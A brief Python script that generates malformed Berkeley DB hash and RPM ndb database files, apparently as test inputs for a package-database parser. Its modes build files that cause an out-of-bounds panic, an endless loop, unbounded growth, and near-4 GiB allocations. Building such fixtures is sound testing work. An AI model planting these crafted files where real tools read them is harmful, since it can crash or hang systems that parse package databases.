import struct,sys,os
mode,out=sys.argv[1],sys.argv[2]
P=4096
def meta(last):
    b=bytearray(P)
    struct.pack_into("<8sIIIIBBBBII",b,0,b"\0"*8,0,0x00061561,9,P,0,8,0,0,0,last)
    return bytes(b)
def hashpage(idx_val, entry=None):
    b=bytearray(P)
    struct.pack_into("<8sIIIHHBB",b,0,b"\0"*8,1,0,0,2,0,0,13)
    struct.pack_into("<HH",b,26,100,idx_val)
    if entry is not None: b[idx_val:idx_val+12]=entry
    return bytes(b)
def overflow(no,nxt,ptype=7,free=100):
    b=bytearray(P)
    struct.pack_into("<8sIIIHHBB",b,0,b"\0"*8,no,0,nxt,0,free,0,ptype)
    return bytes(b)
off=lambda pg: struct.pack("<B3sII",3,b"\0\0\0",pg,100)
if mode=="panic":     # value index points past the page
    d=meta(1)+hashpage(60000)
elif mode=="spin":    # value page is not an overflow page: endless loop
    d=meta(2)+hashpage(200,off(2))+overflow(2,0,ptype=5)
elif mode=="grow":    # overflow page names itself as next: endless append
    d=meta(2)+hashpage(200,off(2))+overflow(2,2)
elif mode=="ndb":     # each slot names a blob of almost 4 GiB
    n=512-2
    d=struct.pack("<IIII4I",0x506d7052,0,1,2,0,0,0,0)
    d+=struct.pack("<IIII",0x746f6c53,1,1024,1)*n
    d=d.ljust(1024*16,b"\0")
    d+=struct.pack("<IIII",0x53626c42,1,0,0xfffffff0)+b"\0"*64
os.makedirs(os.path.dirname(out),exist_ok=True)
open(out,"wb").write(d)
